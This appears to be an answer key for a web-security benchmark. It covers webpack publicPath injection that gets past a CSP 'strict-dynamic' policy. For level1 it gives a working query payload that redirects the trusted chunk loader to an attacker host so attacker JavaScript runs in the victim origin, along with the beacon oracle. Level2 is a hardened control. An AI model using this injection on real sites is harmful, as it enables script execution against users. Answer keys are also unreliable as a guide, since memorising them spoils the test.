# webpack_publicpath — solutions

webpack publicPath injection into a trusted runtime chunk loader protected by CSP `strict-dynamic`.

### webpack_publicpath-level1

`[GET] /webpack_publicpath/level1/?relativeRootPath=%2F%2Flocalhost%3A3000`

- payload: `//localhost:3000`
- context: use the victim server port in place of `3000` when it differs. The payload is the decoded `relativeRootPath` value, wire-encoded as `%2F%2Flocalhost%3A3000`. The bare sandbox page is intentionally inert: load `/webpack_publicpath/harness/?target=level1&relativeRootPath=%2F%2Flocalhost%3A3000` on the victim origin. After the victim iframe loads, the harness sends exactly one same-origin `postMessage` with data `graph TD;A-->B;` and victim target origin. The trusted nonced bootstrap then inserts the fixed webpack chunks from the attacker Host `//localhost:<port>`; attacker chunk JavaScript executes in the victim origin and requests `/beacon/webpack_publicpath_attack`. Oracle: `GET /beacon/log?token=webpack_publicpath_attack` must show a hit whose Referer names the level1 victim page. The simple no-interaction baseline is expected to be false because it neither uses the harness nor sends the trigger.

### webpack_publicpath-level2

`[GET] /webpack_publicpath/level2/?relativeRootPath=%2F%2Flocalhost%3A3000`

- payload: `no payload — control`
- context: same publicPath value, CSP, joining, harness, and trigger as level1, but the hardened probe-URL origin comparison rejects the attacker-origin base before assignment. The loader falls back to victim-origin chunks, whose execution is liveness evidence, and no attack beacon may fire. A finding here is a false positive.
